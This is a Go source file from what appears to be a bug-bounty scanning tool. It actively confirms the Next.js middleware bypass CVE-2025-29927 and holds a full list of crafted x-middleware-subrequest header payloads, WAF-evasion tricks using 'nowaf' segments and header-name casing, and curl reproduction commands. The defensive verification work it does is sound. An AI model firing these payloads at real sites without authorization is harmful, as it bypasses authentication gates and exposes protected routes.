// Package middlewarebypass actively re-verifies and demonstrates a
// nuclei "Next.js Middleware Bypass" (CVE-2025-29927) match rather than
// just trusting nuclei's single-shot template result. Next.js versions
// affected by this CVE skip running middleware entirely -- the common
// place a Next.js app implements auth/redirect gating for whole route
// groups -- when a request carries a crafted x-middleware-subrequest
// header, because the framework's own anti-infinite-loop check (meant
// to stop middleware from re-triggering itself on its own subrequests)
// can be spoofed by any external caller.
//
// "Was this endpoint actually gated, and did the header actually get
// past that gate" has no generic answer for an arbitrary site, so this
// tries two independent baselines before ever trusting a bypass
// attempt: a plain page request (the simplest, most convincing
// reproduction when middleware visibly redirects/blocks ordinary
// navigation), and, if that doesn't show gating, Next.js's own
// internal data-fetch protocol (the X-Nextjs-Data: 1 header) -- the
// exact channel nuclei's own official CVE-2025-29927.yaml template
// uses, because it reliably surfaces Next.js's internal redirect/
// rewrite signal even on an app whose middleware doesn't visibly
// redirect a plain page load. Only a request that was genuinely
// blocked under one of these baselines, and then comes back allowed
// once a bypass header is added, is reported as Exploited=true. A
// target that never shows gating under either baseline, or where no
// known bypass value changes the outcome, is reported honestly as
// unconfirmed rather than guessed at -- the same never-guess-a-result
// approach as jwtscan/nosqli/bolacheck.
//
// This first design (comparing a plain GET against a plain GET plus
// the bypass header, with no X-Nextjs-Data probing at all) was tried
// and found NOT to reproduce a real, deliberately-vulnerable fixture
// server during development: nuclei's own template only ever probes
// the root URL via X-Nextjs-Data: 1, and a plain GET to that same root
// is very often just the public homepage (200, nothing gated) even on
// a genuinely vulnerable app whose *other* routes are the ones
// middleware actually protects. Real, direct testing against a
// fixture reproducing the official template's exact expectations is
// what surfaced this and is why the data-fetch-protocol fallback
// exists at all.
//
// A second real-world gap was found the same way, against an actual
// live scan target that kept reporting "flagged by nuclei, but bypass
// not reproduced" on many different pages at once: nuclei's own
// base_check() sends a RAW request with a hardcoded path ("GET /
// HTTP/1.1") and Host: {{Hostname}} -- it always probes the bare
// domain root, regardless of which specific target URL nuclei was
// invoked against. bbtool feeds nuclei one target per discovered page,
// so the same root-only check fires once per page and nuclei reports
// each page's own URL as matched-at even though the request that
// actually matched was against the domain root, not that page. Confirm
// now always tries the domain root as well as the originally-reported
// URL for exactly this reason -- re-testing only the reported URL
// would almost always fail even on a genuinely (if transiently)
// vulnerable target.
package middlewarebypass

import (
	"context"
	"crypto/tls"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"strings"
	"time"

	"bbtool/internal/httpcheck"
	"bbtool/internal/httpproxy"
	"bbtool/internal/ratelimit"
	"bbtool/internal/rawreq"
)

const SeverityCritical = "critical"

// Finding is one observation or confirmed result from this package.
type Finding struct {
	Title       string
	Severity    string
	Description string
	Evidence    string
	URL         string
	Exploited   bool
	RawRequest  string
}

// middlewareFileNames are every convention Next.js has ever used for
// the middleware file's own internal identity: the plain root-level
// name, a src/ project layout, and the legacy Pages Router name.
var middlewareFileNames = []string{"middleware", "src/middleware", "pages/_middleware"}

// maxRecursionDepthTried bounds how many times a single middleware
// name is repeated when building a candidate chain. Different Next.js
// releases across the affected range (11.1.4 through 15.2.2) enforced
// different depth limits before treating a request as "already run
// through middleware", so this tries every depth up to a generous
// bound rather than guessing one specific number.
const maxRecursionDepthTried = 8

// candidateHeaderValues are every x-middleware-subrequest value worth
// trying to trigger CVE-2025-29927, built once at package init. The
// first is the exact combined chain nuclei's own official
// CVE-2025-29927.yaml template sends (every file name interleaved with
// a "nowaf" segment some deployments' WAF rules are known to pass
// through unfiltered, at the depth nuclei's authors settled on as
// broadly reliable) -- tried first since it's the best-evidenced
// single value. Every remaining entry is a single file name repeated
// 1..maxRecursionDepthTried times, for every name in
// middlewareFileNames, plus a name interleaved with one "nowaf"
// segment -- covering every depth/name combination nuclei's own value
// implicitly bets on, individually, in case a target's specific
// version/config only responds to one of them and not the combined
// chain (a WAF that flags the unusually long combined header, for
// instance, but not a short single-name one).
var candidateHeaderValues = buildCandidateHeaderValues()

func buildCandidateHeaderValues() []string {
	out := []string{
		"src/middleware:nowaf:src/middleware:src/middleware:src/middleware:src/middleware:middleware:middleware:nowaf:middleware:middleware:middleware:pages/_middleware",
	}
	for _, name := range middlewareFileNames {
		for depth := 1; depth <= maxRecursionDepthTried; depth++ {
			parts := make([]string, depth)
			for i := range parts {
				parts[i] = name
			}
			out = append(out, strings.Join(parts, ":"))
		}
		out = append(out, name+":nowaf:"+name)
	}
	return out
}

// middlewareSignalHeaders are the internal Next.js response headers
// that only ever appear when middleware actually ran and issued a
// redirect/rewrite -- the same signal nuclei's own template keys off.
var middlewareSignalHeaders = []string{"X-Nextjs-Redirect", "X-Middleware-Rewrite", "X-Nextjs-Rewrite"}

// looksRejected reports whether body is a WAF/edge block page rather
// than a genuine Next.js response -- a WAF block page can also return
// 200, so a bypass isn't accepted just because the status code looks
// right. Shared with every other prober via httpcheck.LooksLikeBlockPage.

func httpClient(ctx context.Context) *http.Client {
	transport := &http.Transport{TLSClientConfig: &tls.Config{InsecureSkipVerify: true}}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		// Never follow: a middleware auth gate's own signature IS a
		// redirect (usually to a login page) or a 401/403, and that has
		// to be compared directly against what the bypass header
		// produces. Following it would hide the exact thing being
		// detected.
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

type response struct {
	status           int
	bodyLen          int
	body             string
	location         string
	middlewareSignal string // e.g. "X-Middleware-Rewrite: /login", empty if none of middlewareSignalHeaders were present
	rawReq           string
}

func fetch(ctx context.Context, targetURL string, headers map[string]string) (response, error) {
	return doFetch(ctx, targetURL, headers, httpClient(ctx))
}

func doFetch(ctx context.Context, targetURL string, headers map[string]string, client *http.Client) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	rawReq := rawreq.Capture(req)
	resp, err := client.Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	signal := ""
	for _, h := range middlewareSignalHeaders {
		if v := resp.Header.Get(h); v != "" {
			signal = h + ": " + v
			break
		}
	}
	return response{
		status: resp.StatusCode, bodyLen: len(body), body: string(body),
		location: resp.Header.Get("Location"), middlewareSignal: signal, rawReq: rawReq,
	}, nil
}

// headerNameCaseVariants are alternate casings of the
// x-middleware-subrequest header NAME itself (not its value) worth
// trying against a WAF/reverse-proxy rule that strips or blocks the
// header by matching its canonical form specifically -- a real,
// distinct technique class from trying more header VALUES. Go's
// http.Client normally canonicalizes every header name it sends
// (Header.Set always rewrites to "X-Middleware-Subrequest" regardless
// of what case is passed in), so reaching the wire with a different
// casing requires writing directly into the request's header map
// instead (see rawCaseFetch) -- confirmed to actually change what's
// sent on the wire via a raw-socket test during development, not
// assumed. Only tried over HTTP/1.1: HTTP/2 lowercases every header
// name per spec regardless of what a client sends, so this class of
// bypass structurally cannot work over h2.
var headerNameCaseVariants = []string{
	"x-middleware-subrequest",
	"X-MIDDLEWARE-SUBREQUEST",
	"x-Middleware-SubRequest",
}

// http1OnlyClient forces HTTP/1.1 (a non-nil, empty TLSNextProto map
// disables Go's automatic HTTP/2 upgrade) so headerNameCaseVariants
// actually gets a fair test against a target that would otherwise
// negotiate h2, where the casing trick can never work.
func http1OnlyClient(ctx context.Context) *http.Client {
	transport := &http.Transport{
		TLSClientConfig: &tls.Config{InsecureSkipVerify: true},
		TLSNextProto:    map[string]func(string, *tls.Conn) http.RoundTripper{},
	}
	httpproxy.Apply(ctx, transport)
	return &http.Client{
		Timeout:   15 * time.Second,
		Transport: ratelimit.WrapTransport(ctx, transport),
		CheckRedirect: func(req *http.Request, via []*http.Request) error {
			return http.ErrUseLastResponse
		},
	}
}

// rawCaseFetch sends targetURL with every header in baseHeaders set
// normally, plus the bypass header sent under headerName EXACTLY as
// given (bypassing Go's automatic canonicalization by writing directly
// into the request's header map) with value headerValue.
func rawCaseFetch(ctx context.Context, targetURL string, baseHeaders map[string]string, headerName, headerValue string) (response, error) {
	req, err := http.NewRequestWithContext(ctx, http.MethodGet, targetURL, nil)
	if err != nil {
		return response{}, err
	}
	for k, v := range baseHeaders {
		req.Header.Set(k, v)
	}
	req.Header[headerName] = []string{headerValue}
	rawReq := rawreq.Capture(req)
	resp, err := http1OnlyClient(ctx).Do(req)
	if err != nil {
		return response{}, err
	}
	defer resp.Body.Close()
	body, _ := io.ReadAll(io.LimitReader(resp.Body, 64*1024))
	signal := ""
	for _, h := range middlewareSignalHeaders {
		if v := resp.Header.Get(h); v != "" {
			signal = h + ": " + v
			break
		}
	}
	return response{
		status: resp.StatusCode, bodyLen: len(body), body: string(body),
		location: resp.Header.Get("Location"), middlewareSignal: signal, rawReq: rawReq,
	}, nil
}

func looksRejected(body string) bool {
	return httpcheck.LooksLikeBlockPage(body)
}

func locationSuffix(loc string) string {
	if loc == "" {
		return ""
	}
	return " -> " + loc
}

// plainlyBlocked reports whether an ordinary page request looks gated:
// a redirect (very often to a login page) or an explicit denial.
func plainlyBlocked(r response) bool {
	switch r.status {
	case http.StatusMovedPermanently, http.StatusFound, http.StatusSeeOther,
		http.StatusTemporaryRedirect, http.StatusPermanentRedirect,
		http.StatusUnauthorized, http.StatusForbidden:
		return true
	}
	return false
}

// dataModeBlocked reports whether Next.js's internal data-fetch
// protocol shows middleware having run and redirected/rewritten the
// request -- the exact signal nuclei's own template uses, since a
// plain page request alone doesn't always visibly redirect (some
// middleware server-renders the denied page directly at 200 instead).
func dataModeBlocked(r response) bool {
	return r.status == http.StatusTemporaryRedirect && r.middlewareSignal != ""
}

func bypassed(r response) bool {
	// A raw fetch can see 200 + content that's really just a meta-
	// refresh/JS-redirect interstitial -- a real browser opening the
	// URL gets bounced elsewhere (often the homepage or a login page)
	// before ever showing that content, so that's not a genuine bypass
	// either, same as a WAF denial page returned with 200.
	return r.status == http.StatusOK && !looksRejected(r.body) && !httpcheck.LooksLikeClientRedirect(r.body)
}

// attempt captures a baseline under the given extra headers and, only
// if that baseline looks blocked, tries every known bypass header
// value on top of the same extra headers. Returns the confirmed
// Finding and true on a genuine reproduction; ok is false if this
// baseline wasn't blocked at all (caller should try another strategy)
// or an error prevented testing.
func attempt(ctx context.Context, targetURL string, baseHeaders map[string]string,
	blockedFn func(response) bool, label string) (baseline response, blockedHere bool, err error) {
	baseline, err = fetch(ctx, targetURL, baseHeaders)
	if err != nil {
		return response{}, false, err
	}
	return baseline, blockedFn(baseline), nil
}

func domainRoot(rawURL string) string {
	u, err := url.Parse(rawURL)
	if err != nil || u.Scheme == "" || u.Host == "" {
		return ""
	}
	return u.Scheme + "://" + u.Host + "/"
}

func confirmedFinding(reportedURL, testedURL, label string, baseline response, hv string, bypass response) Finding {
	rootNote := ""
	if testedURL != reportedURL {
		rootNote = fmt.Sprintf(
			" nuclei originally reported this against %s -- its own check always probes the bare domain root "+
				"regardless of which page URL it's invoked against, which is what actually reproduced here.",
			reportedURL)
	}
	return Finding{
		Title:     "Next.js Middleware Bypass confirmed (CVE-2025-29927)",
		Severity:  SeverityCritical,
		Exploited: true,
		Description: fmt.Sprintf(
			"%s is gated by Next.js middleware -- %s returns HTTP %d%s -- but sending the header "+
				"\"x-middleware-subrequest: %s\" makes this Next.js build skip running its own middleware entirely. "+
				"The request then reaches the target directly and returns HTTP 200 with no credentials at all. Any "+
				"auth/redirect/rewrite logic implemented in middleware (the common way a Next.js app protects a whole "+
				"route group, e.g. /admin or /dashboard) is bypassed this way for every route it covers, not just this "+
				"one URL.%s",
			testedURL, label, baseline.status, locationSuffix(baseline.location), hv, rootNote),
		Evidence: fmt.Sprintf(
			"Baseline (%s): HTTP %d%s%s, %d byte body\nWith bypass header:            HTTP %d, %d byte body\n\n"+
				"Reproduce:\ncurl -i %q\ncurl -i -H \"x-middleware-subrequest: %s\" %q",
			label, baseline.status, locationSuffix(baseline.location),
			func() string {
				if baseline.middlewareSignal != "" {
					return " (" + baseline.middlewareSignal + ")"
				}
				return ""
			}(), baseline.bodyLen,
			bypass.status, bypass.bodyLen,
			testedURL, hv, testedURL),
		URL: testedURL, RawRequest: bypass.rawReq,
	}
}

// Confirm actively tries to reproduce a nuclei CVE-2025-29927 match
// against targetURL. It tests two URLs -- targetURL itself (in case
// nuclei's endpoint_check flow genuinely found that exact page
// vulnerable via extracted-link testing) and the bare domain root
// (what nuclei's base_check flow ALWAYS probes via a hardcoded raw
// request, regardless of which target it was invoked against -- see
// package doc) -- each under two independent baselines (a plain
// request, and Next.js's own internal data-fetch protocol), trying
// every known bypass header value against whichever combination
// actually shows gating. This is deliberately thorough rather than
// giving up after one shot: a real scan reported the identical
// "critical" match on many unrelated pages of the same site
// simultaneously, which only makes sense if the actual probe nuclei
// ran was against something common to all of them (the domain root),
// not each page's own path.
func Confirm(ctx context.Context, targetURL string) Finding {
	strategies := []struct {
		label     string
		headers   map[string]string
		blockedFn func(response) bool
	}{
		{"a plain request", nil, plainlyBlocked},
		{"Next.js's internal data-fetch protocol (X-Nextjs-Data: 1)", map[string]string{"X-Nextjs-Data": "1"}, dataModeBlocked},
	}

	testURLs := []string{targetURL}
	if root := domainRoot(targetURL); root != "" && root != targetURL {
		testURLs = append(testURLs, root)
	}

	for _, testURL := range testURLs {
		for _, s := range strategies {
			baseline, blocked, err := attempt(ctx, testURL, s.headers, s.blockedFn, s.label)
			if err != nil || !blocked {
				continue
			}

			for _, hv := range candidateHeaderValues {
				bypassHeaders := map[string]string{"x-middleware-subrequest": hv}
				for k, v := range s.headers {
					bypassHeaders[k] = v
				}
				bypass, err := fetch(ctx, testURL, bypassHeaders)
				if err != nil {
					continue
				}
				if bypassed(bypass) {
					// Re-verify the EXACT baseline (no bypass header) one
					// more time before trusting this as a real bypass. A
					// WAF/rate-limiter with time-based state (a temporary
					// block that self-clears, a rate-limit window that
					// resets) could make a candidate header value
					// coincidentally "succeed" simply because enough
					// wall-clock time passed since the initial baseline
					// check above -- not because that specific header
					// value caused Next.js to skip its middleware. If the
					// fresh re-check no longer shows blocked, the block
					// may have simply cleared on its own; don't attribute
					// that to this header value.
					freshBaseline, freshErr := fetch(ctx, testURL, s.headers)
					if freshErr != nil || !s.blockedFn(freshBaseline) {
						continue
					}
					return confirmedFinding(targetURL, testURL, s.label, baseline, hv, bypass)
				}
			}
		}
	}

	// Only a genuinely confirmed bypass is ever listed -- a fetch error,
	// "wasn't even gated on re-check", or "gated but no known header
	// value got past it" are all real, honest outcomes worth knowing
	// about, but per the project's listing rule, an access-control-
	// bypass check only belongs in the findings list when a real block
	// was observed AND actually bypassed. Every other case returns an
	// empty Finding{} rather than an info-level "tried, nothing found"
	// entry cluttering a client-facing report.
	return Finding{}
}
